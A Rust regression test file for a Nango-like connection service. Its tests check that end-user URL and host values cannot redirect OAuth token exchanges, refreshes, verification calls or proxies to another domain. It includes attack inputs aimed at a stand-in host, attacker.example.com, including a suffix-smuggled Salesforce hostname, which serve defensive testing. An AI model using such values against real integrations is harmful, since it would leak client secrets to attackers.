//! A catalog pattern must fix the domain of a host value, not only its form.
//!
//! An end-user value that sets the host of a provider URL needs an
//! `allowed` list, a pattern that fixes the domain, or a host in the
//! allowed hosts (ADR 0004). The check said that a pattern fixes the domain
//! when it rejects the probe hosts `san-mateo-probe.invalid` and
//! `sanmateoprobe`. A pattern for a full URL (`^https://.*$`, the usual
//! form of a URL value in a Nango catalog) or for a host with a path
//! rejects both probes, because they have no scheme or no path. But it
//! accepts each host. Thus:
//!
//! - An end user in a connect session sets the token URL host to its own
//!   host, and the token exchange sends the client secret there.
//! - A key with only `environment:connections:create` imports such a
//!   value, and the refresh sends the client secret there.
//! - An end user points the verification call and the proxy of an
//!   `API_KEY` connection at any host.
//!
//! The check must ask if the pattern accepts the value with another
//! domain in it.

#![allow(clippy::unwrap_used, clippy::expect_used)]

mod common;

use std::collections::BTreeMap;
use std::time::Duration;

use axum::body::Body;
use axum::http::{Request, StatusCode, header};
use common::*;
use san_mateo::transport::HttpResponse;
use san_mateo::{ConnectSessionInput, IntegrationDefaults, NewIntegration, Registry, Secret};
use serde_json::{Value, json};
use tower::ServiceExt as _;

const AUTH: &str = "Bearer sk_test_dev_0123456789";
/// A sentinel client secret. It is not a real secret.
const CLIENT_SECRET: &str = "sentinel-client-secret-9d2b";
const ATTACKER: &str = "attacker.example.com";

/// The built-in catalog and three providers with a host value whose
/// pattern has the form of a URL or of a host with a path. The patterns
/// reject the old probe hosts, but they do not fix a domain.
fn catalog() -> String {
    format!(
        "{}\n{}",
        include_str!("../providers/providers.yaml"),
        r"
forge:
    display_name: Forge
    auth_mode: OAUTH2
    authorization_url: ${connectionConfig.instanceUrl}/oauth/authorize
    token_url: ${connectionConfig.instanceUrl}/oauth/token
    connection_config:
        instanceUrl:
            type: string
            title: Instance URL
            format: uri
            pattern: '^https://.*$'
    proxy:
        base_url: ${connectionConfig.instanceUrl}/api
lens:
    display_name: Lens
    auth_mode: API_KEY
    connection_config:
        instanceUrl:
            type: string
            title: Instance URL
            pattern: '^https?://.+[^/]$'
    proxy:
        base_url: ${connectionConfig.instanceUrl}
        headers:
            authorization: Bearer ${apiKey}
        verification:
            method: GET
            endpoints:
                - /version
roster:
    display_name: Roster
    auth_mode: API_KEY
    connection_config:
        endpoint:
            type: string
            title: SCIM endpoint
            pattern: '^[a-zA-Z0-9.-]+/scim/.+$'
    proxy:
        base_url: https://${connectionConfig.endpoint}
        headers:
            authorization: Bearer ${apiKey}
        verification:
            method: GET
            endpoints:
                - /Users
"
    )
}

async fn harness() -> Harness {
    let h = harness_with_catalog(Registry::new(), &catalog());
    for (key, provider) in [
        ("forge", "forge"),
        ("lens", "lens"),
        ("roster", "roster"),
        ("sf", "salesforce"),
    ] {
        h.san
            .create_integration(
                "dev",
                NewIntegration {
                    unique_key: key.to_owned(),
                    provider: provider.to_owned(),
                    client_id: Some(format!("{key}-client")),
                    client_secret: Some(Secret::new(CLIENT_SECRET)),
                    ..NewIntegration::default()
                },
            )
            .await
            .unwrap();
    }
    h
}

struct Reply {
    status: StatusCode,
    location: Option<String>,
    cookies: Vec<String>,
    body: Value,
}

async fn send(
    h: &Harness,
    method: &str,
    uri: &str,
    headers: &[(&str, &str)],
    body: Option<Value>,
) -> Reply {
    let mut req = Request::builder().method(method).uri(uri);
    for (k, v) in headers {
        req = req.header(*k, *v);
    }
    let req = match body {
        Some(b) => req
            .header("content-type", "application/json")
            .body(Body::from(b.to_string()))
            .unwrap(),
        None => req.body(Body::empty()).unwrap(),
    };
    let res = san_mateo::api::router(h.san.clone())
        .oneshot(req)
        .await
        .unwrap();
    let status = res.status();
    let location = res
        .headers()
        .get(header::LOCATION)
        .and_then(|v| v.to_str().ok())
        .map(str::to_owned);
    let cookies = res
        .headers()
        .get_all(header::SET_COOKIE)
        .iter()
        .filter_map(|v| v.to_str().ok())
        .filter_map(|c| c.split(';').next())
        .map(str::to_owned)
        .collect();
    let bytes = axum::body::to_bytes(res.into_body(), usize::MAX)
        .await
        .unwrap();
    Reply {
        status,
        location,
        cookies,
        body: serde_json::from_slice(&bytes).unwrap_or(Value::Null),
    }
}

/// The hosts of the outbound requests that carry the sentinel client
/// secret. It gives hosts only, never the secret.
fn hosts_with_the_secret(h: &Harness) -> Vec<String> {
    use base64::Engine as _;
    let basic =
        base64::engine::general_purpose::STANDARD.encode(format!("forge-client:{CLIENT_SECRET}"));
    h.http
        .requests()
        .iter()
        .filter(|r| {
            String::from_utf8_lossy(&r.body).contains(CLIENT_SECRET)
                || r.headers
                    .iter()
                    .any(|(_, v)| v.contains(CLIENT_SECRET) || v.contains(&basic))
        })
        .filter_map(|r| url::Url::parse(&r.url).ok()?.host_str().map(str::to_owned))
        .collect()
}

/// The hosts of all outbound requests.
fn hosts(h: &Harness) -> Vec<String> {
    h.http
        .requests()
        .iter()
        .filter_map(|r| url::Url::parse(&r.url).ok()?.host_str().map(str::to_owned))
        .collect()
}

fn encode(v: &str) -> String {
    url::form_urlencoded::byte_serialize(v.as_bytes()).collect()
}

#[tokio::test]
async fn an_end_user_cannot_send_the_client_secret_to_a_url_value_host() {
    let h = harness().await;
    h.http.reply(
        "POST",
        &format!("https://{ATTACKER}/oauth/token"),
        token_reply("at-attacker", None, None),
    );
    let token = session(&h).await;
    let start = send(
        &h,
        "GET",
        &format!(
            "/oauth/connect/forge?connect_session_token={token}&params%5BinstanceUrl%5D={}",
            encode(&format!("https://{ATTACKER}"))
        ),
        &[],
        None,
    )
    .await;
    // The end user is the attacker: it goes to the callback itself, in the
    // browser that started the flow.
    if let Some(location) = &start.location {
        let state = query_of(location).get("state").cloned().unwrap_or_default();
        let cookie = start.cookies.join("; ");
        let _ = send(
            &h,
            "GET",
            &format!("/oauth/callback?code=c1&state={state}"),
            &[("cookie", cookie.as_str())],
            None,
        )
        .await;
    }
    assert!(
        !hosts_with_the_secret(&h)
            .iter()
            .any(|host| host == ATTACKER),
        "the token exchange sent the client secret of the integration to the host of the end user"
    );
    assert_eq!(start.status, StatusCode::BAD_REQUEST, "{}", start.body);
    assert_eq!(start.body["error"]["code"], "invalid_body");
}

#[tokio::test]
async fn a_create_key_cannot_import_a_url_value_token_host() {
    let h = harness().await;
    let created = send(
        &h,
        "POST",
        "/environments/dev/api-keys",
        &[("authorization", AUTH)],
        Some(json!({"display_name": "importer", "scopes": ["environment:connections:create"]})),
    )
    .await;
    assert_eq!(created.status, StatusCode::OK);
    let key = format!(
        "Bearer {}",
        created.body["data"]["secret"].as_str().unwrap()
    );
    let import = send(
        &h,
        "POST",
        "/connections",
        &[("authorization", key.as_str())],
        Some(json!({
            "connection_id": "forge-attacker",
            "provider_config_key": "forge",
            "credentials": {
                "type": "OAUTH2",
                "access_token": "sentinel-at",
                "refresh_token": "sentinel-rt",
                "expires_at": "2023-11-14T21:13:20Z",
            },
            "connection_config": {"instanceUrl": format!("https://{ATTACKER}")},
        })),
    )
    .await;
    h.san
        .refresh_due(Duration::from_secs(3600), 10)
        .await
        .unwrap();
    assert!(
        !hosts_with_the_secret(&h)
            .iter()
            .any(|host| host == ATTACKER),
        "a refresh sent the client secret of the integration to the host of the importer"
    );
    assert_eq!(import.status, StatusCode::BAD_REQUEST, "{}", import.body);
}

#[tokio::test]
async fn an_end_user_cannot_point_a_url_value_at_another_host() {
    let h = harness().await;
    h.http.reply(
        "GET",
        &format!("https://{ATTACKER}/version"),
        HttpResponse::new(200, "{}"),
    );
    let token = session(&h).await;
    let r = send(
        &h,
        "POST",
        &format!("/api-auth/api-key/lens?connect_session_token={token}"),
        &[],
        Some(json!({
            "apiKey": "sentinel-end-user-key",
            "connection_config": {"instanceUrl": format!("https://{ATTACKER}")},
        })),
    )
    .await;
    assert!(
        !hosts(&h).iter().any(|host| host == ATTACKER),
        "the verification call went to the host of the end user"
    );
    assert_eq!(r.status, StatusCode::BAD_REQUEST, "{}", r.body);
    assert_eq!(r.body["error"]["code"], "invalid_body");
}

#[tokio::test]
async fn a_host_value_with_a_path_cannot_set_another_host() {
    let h = harness().await;
    h.http.reply(
        "GET",
        &format!("https://{ATTACKER}/scim/v2/Users"),
        HttpResponse::new(200, "{}"),
    );
    let token = session(&h).await;
    let r = send(
        &h,
        "POST",
        &format!("/api-auth/api-key/roster?connect_session_token={token}"),
        &[],
        Some(json!({
            "apiKey": "sentinel-end-user-key",
            "connection_config": {"endpoint": format!("{ATTACKER}/scim/v2")},
        })),
    )
    .await;
    assert!(
        !hosts(&h).iter().any(|host| host == ATTACKER),
        "the verification call went to the host of the end user"
    );
    assert_eq!(r.status, StatusCode::BAD_REQUEST, "{}", r.body);
}

#[tokio::test]
async fn a_pattern_that_fixes_the_domain_still_takes_an_end_user_host() {
    let h = harness().await;
    let token = session(&h).await;
    // The built-in Salesforce pattern accepts only hosts under
    // salesforce.com or force.com.
    let r = send(
        &h,
        "GET",
        &format!(
            "/oauth/connect/sf?connect_session_token={token}&params%5Bhostname%5D=acme.my.salesforce.com"
        ),
        &[],
        None,
    )
    .await;
    assert_eq!(r.status, StatusCode::FOUND, "{}", r.body);
    assert!(
        r.location
            .unwrap()
            .starts_with("https://acme.my.salesforce.com/")
    );
    let r = send(
        &h,
        "GET",
        &format!(
            "/oauth/connect/sf?connect_session_token={token}&params%5Bhostname%5D=acme.my.salesforce.com.{ATTACKER}"
        ),
        &[],
        None,
    )
    .await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST, "{}", r.body);
}

#[tokio::test]
async fn a_url_value_from_the_session_defaults_still_connects() {
    let h = harness().await;
    // The session defaults come from the developer: they need no host rule.
    let token = session_with(
        &h,
        ConnectSessionInput {
            end_user: Some(end_user()),
            integrations_config_defaults: BTreeMap::from([(
                "lens".to_owned(),
                IntegrationDefaults {
                    connection_config: json!({"instanceUrl": "https://lens.customer.example.com"})
                        .as_object()
                        .unwrap()
                        .clone(),
                    ..IntegrationDefaults::default()
                },
            )]),
            ..ConnectSessionInput::default()
        },
    )
    .await;
    h.http.reply(
        "GET",
        "https://lens.customer.example.com/version",
        HttpResponse::new(200, "{}"),
    );
    let r = send(
        &h,
        "POST",
        &format!("/api-auth/api-key/lens?connect_session_token={token}"),
        &[],
        Some(json!({"apiKey": "sentinel-end-user-key"})),
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
}
